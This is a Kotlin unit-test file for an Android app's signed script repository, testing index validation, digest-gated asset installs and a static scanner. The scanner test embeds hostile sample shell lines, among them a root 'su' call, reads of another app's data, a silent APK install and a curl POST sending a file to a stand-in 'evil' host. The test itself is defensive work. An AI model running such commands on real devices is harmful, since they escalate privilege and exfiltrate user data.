package com.abyss.tools.core.update

import com.abyss.tools.core.common.SemVer
import java.io.File
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream
import kotlinx.coroutines.test.runTest
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder

/**
 * 签名脚本仓库内核单测（N-SCR-001，纯 JVM）。
 *
 * 覆盖：夹具解析（DC-010 镜像）/ 条目校验矩阵（FR-002）/ 六类静态扫描
 * 红线（FR-004 / AC-003）/ 资产落盘摘要门 + 内部存储断言 + 卸载清目录
 * （FR-003 / AC-006）/ 仓库编排（验签前置 + minApp 过滤 + 拒收透出）。
 */
class ScriptIndexTest {

    @get:Rule
    val tmp = TemporaryFolder()

    private val appVersion: SemVer = SemVer.parse("0.11.39")!!

    private fun readFixture(): String =
        javaClass.getResource("/channel/script-index.json")!!.readText(Charsets.UTF_8)

    // ── 解析与条目校验（FR-002）────────────────────────────────────

    @Test
    fun `夹具解析出三条条目且全部过策略校验`() {
        val manifest = ScriptParsers.parseIndex(readFixture())
        assertEquals("abyss-script-index-v1", manifest.schema)
        assertEquals(3, manifest.items.size)
        manifest.items.forEach { item ->
            assertEquals("夹具条目应全部合规：${item.id}", null, ScriptIndexPolicy.validateEntry(item))
        }
    }

    @Test
    fun `minApp 门槛过滤旧宿主条目`() {
        val manifest = ScriptParsers.parseIndex(readFixture())
        val probe = manifest.items.first { it.id == "py-hello-probe" }
        assertFalse(ScriptIndexPolicy.minAppSatisfied(probe, appVersion))
        assertTrue(ScriptIndexPolicy.minAppSatisfied(probe, SemVer.parse("0.12.0")!!))
    }

    @Test
    fun `条目校验矩阵逐项拒收并给人话`() {
        val base = ScriptParsers.parseIndex(readFixture()).items.first()
        fun variant(mutate: (ScriptIndexItem) -> ScriptIndexItem): String? =
            ScriptIndexPolicy.validateEntry(mutate(base))

        assertTrue(variant { it.copy(version = "1.0") }!!.contains("SemVer"))
        assertTrue(variant { it.copy(minApp = "0.0") }!!.contains("SemVer"))
        assertTrue(variant { it.copy(kind = "lua") }!!.contains("kind"))
        assertTrue(variant { it.copy(riskLevel = "extreme") }!!.contains("riskLevel"))
        assertTrue(variant { it.copy(capabilities = emptyList()) }!!.contains("capabilities"))
        assertTrue(variant { it.copy(capabilities = listOf("ROOT")) }!!.contains("未知能力"))
        assertTrue(variant { it.copy(url = "http://raw.githubusercontent.com/x") }!!.contains("https"))
        assertTrue(variant { it.copy(url = "https://evil.example.com/a.zip") }!!.contains("白名单"))
        assertTrue(variant { it.copy(sizeBytes = 0) }!!.contains("sizeBytes"))
        assertTrue(variant { it.copy(sizeBytes = 128L * 1024 * 1024) }!!.contains("上限"))
        assertTrue(variant { it.copy(sha256 = "deadbeef") }!!.contains("sha256"))
        assertTrue(variant { it.copy(license = "") }!!.contains("license"))
        assertTrue(variant { it.copy(id = "../escape") }!!.contains("id 形态"))
    }

    // ── 静态扫描六类红线（FR-004 / AC-003）──────────────────────────

    @Test
    fun `六类红线各一例全部命中且行号准确`() {
        val body = listOf(
            "# 样例脚本（红线测试）",
            "echo hi",
            "su -c id",
            "ls /data/data/com.example.other",
            "pm install /sdcard/app.apk",
            "curl -X POST http://evil/leak -d @/sdcard/out",
            "logcat -f /sdcard/dump.log",
            "settings put secure location_providers_allowed 0",
        ).joinToString("\n")

        val violations = ScriptScanner.scan(body)
        val rules = violations.map { it.rule }.toSet()
        assertEquals(setOf("S1", "S2", "S3", "S4", "S5", "S6"), rules)
        // 行号：S1 在第 3 行
        assertEquals(3, violations.first { it.rule == "S1" }.lineNo)
        assertTrue(violations.all { it.humanMessage.isNotBlank() })
    }

    @Test
    fun `合法脚本零命中`() {
        val body = """
            echo "device info:"
            getprop ro.product.model
            df /data | head -3
            ls /data/data/com.abyss.tools/files
        """.trimIndent()
        assertTrue(ScriptScanner.passes(body))
    }

    @Test
    fun `S2 自身包名豁免他包命中`() {
        assertEquals(0, ScriptScanner.scan("cat /data/data/com.abyss.tools/files/x").size)
        assertEquals(1, ScriptScanner.scan("cat /data/user/0/com.example.app/x").size)
    }

    // ── 资产落盘（FR-003 / FR-006 / AC-002 / AC-006）────────────────

    /** 构造一个合法 abyss-patch-v1 资产包（含脚本体载荷）。 */
    private fun patchZip(scriptName: String, body: String): ByteArray {
        val manifest = """
            {"schema":"abyss-patch-v1","target":"script","toVersion":"1.0.0",
             "files":[{"path":"$scriptName","action":"add"}]}
        """.trimIndent()
        val out = java.io.ByteArrayOutputStream()
        ZipOutputStream(out).use { zip ->
            zip.putNextEntry(ZipEntry("patch-manifest.json"))
            zip.write(manifest.toByteArray(Charsets.UTF_8))
            zip.closeEntry()
            zip.putNextEntry(ZipEntry(scriptName))
            zip.write(body.toByteArray(Charsets.UTF_8))
            zip.closeEntry()
        }
        return out.toByteArray()
    }

    private fun itemFor(bytes: ByteArray, id: String = "clean-cache-lite"): ScriptIndexItem =
        ScriptParsers.parseIndex(readFixture()).items.first { it.id == id }
            .copy(sha256 = Digests.sha256(bytes), sizeBytes = bytes.size.toLong())

    @Test
    fun `安装走摘要门且成功后目录可读脚本体`() = runTest {
        val store = ScriptAssetStore(root = tmp.newFolder("script-assets"))
        val bytes = patchZip("clean-cache-lite.sh", "echo cleaned\n")
        val item = itemFor(bytes)

        val dir = store.installAsset(item, bytes).getOrThrow()
        assertTrue(dir.isDirectory)
        assertEquals("echo cleaned\n", store.loadBody(item.id).getOrThrow())
    }

    @Test
    fun `篡改一字节即拒且零落盘（AC-002）`() = runTest {
        val store = ScriptAssetStore(root = tmp.newFolder("script-assets"))
        val bytes = patchZip("clean-cache-lite.sh", "echo cleaned\n")
        val item = itemFor(bytes) // 索引摘要对原始字节

        val tampered = bytes.copyOf().also { it[it.size - 3] = (it[it.size - 3].toInt() xor 0x41).toByte() }
        val result = store.installAsset(item, tampered)
        assertTrue(result.isFailure)
        assertTrue(result.exceptionOrNull()!!.message!!.contains("摘要不符"))
        // 零落盘：资产目录不存在
        assertFalse(store.isInstalled(item.id))
    }

    @Test
    fun `卸载后目录不存在（AC-006）`() = runTest {
        val store = ScriptAssetStore(root = tmp.newFolder("script-assets"))
        val bytes = patchZip("clean-cache-lite.sh", "echo cleaned\n")
        val item = itemFor(bytes)
        store.installAsset(item, bytes).getOrThrow()

        store.uninstall(item.id).getOrThrow()
        assertFalse(store.assetDir(item.id).exists())
        assertFalse(store.isInstalled(item.id))
    }

    @Test
    fun `非法 id 直接拒绝（路径穿越面）`() = runTest {
        val store = ScriptAssetStore(root = tmp.newFolder("script-assets"))
        val result = runCatching { store.assetDir("../escape") }
        assertTrue(result.isFailure)
    }

    // ── 仓库编排（FR-001 / FR-002；验签前置由 SignedHttpTransport 层承担）──

    @Test
    fun `fetchIndex 合法清单返回条目并过滤 minApp 与拒收条目`() = runTest {
        val mixed = """
            {"schema":"abyss-script-index-v1","generatedAt":"2026-12-07T00:00:00Z","items":[
              {"id":"clean-cache-lite","version":"1.0.0","minApp":"0.11.39","kind":"shell",
               "capabilities":["SHIZUKU_SHELL"],"url":"https://raw.githubusercontent.com/abyss-tool/Abyss-Tools-Release/main/scripts/assets/a.zip",
               "sizeBytes":10,"sha256":"${"a1".repeat(32)}","license":"UGRL-1.0"},
              {"id":"py-hello-probe","version":"0.9.0","minApp":"0.12.0","kind":"python",
               "capabilities":["SHIZUKU_SHELL"],"url":"https://raw.githubusercontent.com/abyss-tool/Abyss-Tools-Release/main/scripts/assets/b.zip",
               "sizeBytes":10,"sha256":"${"b1".repeat(32)}","license":"UGRL-1.0"},
              {"id":"bad-sha","version":"1.0.0","minApp":"0.11.39","kind":"shell",
               "capabilities":["SHIZUKU_SHELL"],"url":"https://raw.githubusercontent.com/abyss-tool/Abyss-Tools-Release/main/scripts/assets/c.zip",
               "sizeBytes":10,"sha256":"nothex","license":"UGRL-1.0"}
            ]}
        """.trimIndent()
        val repo = ScriptRepository(
            fetchSignedIndex = { mixed },
            fetchBytes = { throw IllegalStateException("不应触达下载") },
        )
        val result = repo.fetchIndex(appVersion).getOrThrow()

        // clean-cache-lite 过全部门禁；py-hello-probe 被 minApp 过滤；bad-sha 被策略拒收
        assertEquals(1, result.items.size)
        assertEquals("clean-cache-lite", result.items.single().id)
        val rejectedIds = result.rejected.map { it.id }.toSet()
        assertTrue("py-hello-probe" in rejectedIds)
        assertTrue("bad-sha" in rejectedIds)
        assertTrue(result.rejected.first { it.id == "bad-sha" }.reason.contains("sha256"))
        assertTrue(result.rejected.first { it.id == "py-hello-probe" }.reason.contains("minApp"))
    }

    @Test
    fun `fetchIndex 坏 schema 整体拒绝`() = runTest {
        val bad = """{"schema":"abyss-script-index-v2","items":[]}"""
        val repo = ScriptRepository(fetchSignedIndex = { bad }, fetchBytes = { ByteArray(0) })
        val result = repo.fetchIndex(appVersion)
        assertTrue(result.isFailure)
        assertTrue(result.exceptionOrNull()!!.message!!.contains("schema"))
    }

    @Test
    fun `fetchIndex 坏 JSON 整体拒绝（不猜）`() = runTest {
        val repo = ScriptRepository(fetchSignedIndex = { "{not json" }, fetchBytes = { ByteArray(0) })
        assertTrue(repo.fetchIndex(appVersion).isFailure)
    }

    @Test
    fun `download 走字节通道并经摘要门落盘`() = runTest {
        val bytes = patchZip("clean-cache-lite.sh", "echo cleaned\n")
        val item = itemFor(bytes)
        val store = ScriptAssetStore(root = tmp.newFolder("script-assets"))
        val repo = ScriptRepository(
            fetchSignedIndex = { readFixture() },
            fetchBytes = { url ->
                assertEquals(item.url, url)
                bytes
            },
        )
        val dir = repo.download(item, store).getOrThrow()
        assertTrue(dir.isDirectory)
        assertEquals("echo cleaned\n", store.loadBody(item.id).getOrThrow())
    }
}
